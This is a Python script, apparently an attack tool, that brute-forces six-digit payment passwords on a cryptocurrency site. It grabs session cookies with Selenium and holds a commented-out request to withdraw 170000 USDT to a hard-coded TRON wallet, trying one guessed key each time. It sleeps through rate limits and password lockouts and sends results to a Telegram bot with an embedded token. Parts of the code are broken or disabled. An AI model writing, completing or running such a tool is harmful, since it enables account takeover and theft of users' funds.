import requests
import random
import json
import time
import sys
from selenium import webdriver
from selenium.webdriver.support.ui import WebDriverWait
    
def genKey():
    number = random.randint(100000, 999999)
    return str(number)

def getKeysFile(filename):
    try:
        with open(filename, 'r') as file:
            return file.read().split()
    except Exception as e:
        raise(e)

def telegram(result:str):
    TOKEN = "9132282870:AAFz--gpUm2xp3DadDq1Liw_nBHbh83TiE8"
    CHAT_ID = "7392182547"

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data)


def req(key: str):
    #try:
    
    driver = webdriver.Chrome()
    driver.get("https://ethu.cc")

    WebDriverWait(driver, 10).until(lambda d: len(d.get_cookies()) > 0)

    cookies = driver.get_cookies()
    cookie_header = "; ".join(f"{c['name']}={c['value']}" for c in cookies)
    print(cookie_header)
'''
        withdraw : "https://ethu.cc/api/v1/withdrawal/apply"

        headers

        payload = {
            "network": "tron",
            "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
            "amount_usdt": "170000",
            "payment_password": key
        }
        response = session.post(withdraw, json=payload, headers=headers, timeout=10)

        print(f"{response.text} {key}")
        return response.text
    except Exception as e:
        print(e)
        return None
        '''

def isNotExistKey(key, keys: set):
    if key not in keys: return True
    return False

def addKey(key, keys: set):
    keys.add(key)

def run(key, keys):
    timeout = random.randint(2, 10)
    if isNotExistKey(key, keys):
        response = req(key)
        message = json.loads(response)["message"]
        if response is None:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return False
        elif message == "Too Many Attempts.":
            time.sleep(timeout)
            return False
        elif message == "auth.errors.paymentPasswordLocked":
            time.sleep(305)
            return False
        else:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return True
        

keys = set()

try:
    keysfile = getKeysFile(sys.argv[1])
    i = 0
    while(i < len(keysfile)):
        limit = run(keysfile[i], keys)
        if limit: i += 1
except Exception as e:
    print(e)
